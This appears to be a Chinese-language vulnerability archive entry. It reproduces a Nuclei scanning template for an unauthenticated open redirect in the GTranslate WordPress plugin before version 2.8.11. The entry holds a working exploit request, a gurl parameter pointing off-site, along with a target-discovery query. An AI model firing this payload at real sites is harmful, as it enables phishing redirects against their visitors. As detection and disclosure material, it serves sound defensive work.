---
title: 'wp-gtranslate-open-redirect: GTranslate < 2.8.11 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: gtranslate
product: GTranslate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-gtranslate-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/Tkj8ufzJl4OMVv157gmZYQy90m0ckqxbH-9WNjvHkqSCG7wFG600RtHuhq3L0Xvzs1zDysUkyYyblkwlMi-bedpKZhOAyZMiZvhEPA
references:
- https://wpscan.com/vulnerability/d4da110e-4351-49b8-b7a1-8be24895d2fa/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/gtranslate/translate-wordpress-with-gtranslate-2810-open-redirect
- https://www.pluginvulnerabilities.com/2017/02/17/open-redirect-vulnerability-in-gtranslate/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-translate-wordpress-with-gtranslate-open-redirect-2-8-10
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-translate-wordpress-with-gtranslate-open-redirect-2-8-10/
- https://s4e.io/tools/wordpress-gtranslate-open-redirect
- https://wordpress.org/plugins/gtranslate/
- https://wpscan.com/plugin/gtranslate/
---

# wp-gtranslate-open-redirect: GTranslate < 2.8.11 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Tkj8ufzJl4OMVv157gmZYQy90m0ckqxbH-9WNjvHkqSCG7wFG600RtHuhq3L0Xvzs1zDysUkyYyblkwlMi-bedpKZhOAyZMiZvhEPA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GTranslate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Translate WordPress with GTranslate WordPress plugin was affected by an Unauthenticated Open Redirect security vulnerability.

## PoC

```yaml
id: wp-gtranslate-open-redirect

info:
  name: GTranslate < 2.8.11 - Open Redirect
  author: DhiyaneshDk,ritikchaddha
  severity: medium
  description: |
    The Translate WordPress with GTranslate WordPress plugin was affected by an Unauthenticated Open Redirect security vulnerability.
  impact: |
    Allows attackers to redirect to the malicious site.
  remediation: |
    Update GTranslate plugin to the fixed version 2.8.11
  reference:
    - https://wpscan.com/vulnerability/d4da110e-4351-49b8-b7a1-8be24895d2fa/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
    cpe: cpe:2.3:a:gtranslate:gtranslate:*:*:*:*:*:wordpress:*:*
  metadata:
    max-request: 1
    vendor: gtranslate
    product: gtranslate
    framework: wordpress
    fofa-query: body="/wp-content/plugins/gtranslate"
  tags: wordpress,wp,wp-plugin,gtranslate,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/gtranslate/url_addon/gtranslate.php?glang=en&gurl=/oast.me"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)?(?:[a-zA-Z0-9\-_\.@]*)oast\.me\/?(\/|[^.].*)?$'
# digest: 4a0a0047304502206a92fa09b0d942701c656ef37e92d4cc1dde55ea54b61b48442b815e928a0509022100cb3f15c358fa872893c9a5098985ea10c0b95f4fbf7a6571fefffc319617175f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-gtranslate-open-redirect-gtranslate-2-8-11-open-redirect.yaml`](../../pocs/2025/2025_wp-gtranslate-open-redirect-gtranslate-2-8-11-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-gtranslate-open-redirect.yaml
- https://wpscan.com/vulnerability/d4da110e-4351-49b8-b7a1-8be24895d2fa/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/gtranslate/translate-wordpress-with-gtranslate-2810-open-redirect
- https://www.pluginvulnerabilities.com/2017/02/17/open-redirect-vulnerability-in-gtranslate/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-translate-wordpress-with-gtranslate-open-redirect-2-8-10
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-translate-wordpress-with-gtranslate-open-redirect-2-8-10/
- https://s4e.io/tools/wordpress-gtranslate-open-redirect
- https://wordpress.org/plugins/gtranslate/
- https://wpscan.com/plugin/gtranslate/
